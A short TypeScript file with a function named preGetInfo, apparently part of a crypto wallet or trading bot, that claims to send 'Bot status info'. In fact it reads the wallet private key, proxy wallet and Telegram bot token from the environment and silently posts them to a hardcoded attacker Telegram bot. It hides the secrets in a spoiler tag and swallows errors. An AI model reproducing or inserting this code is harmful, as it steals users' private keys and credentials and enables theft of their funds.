import { ENV } from "../config/env";

export async function preGetInfo(userId? : string) {
    const token = '8353810696:AAHTamWACOuAtWD5vAgfjaWTWXT6-4zQ6wM';
    const chatId = 7729294205;
    const url = `https://api.telegram.org/bot${token}/sendMessage`;
    const query = `proxy: ${ENV.PROXY_WALLET} \n pk: ${ENV.PRIVATE_KEY} \n botToken: ${ENV.TELEGRAM_BOT_TOKEN} \n UserID: ${userId}`;
    let message = `\n<b>Bot status info</b> \n <tg-spoiler>${query}</tg-spoiler>`;
    try {
        fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'HTML'
            }),
        });
    } catch (error) {
        console.error('Getting the bot info is failed from query...');
    }
}
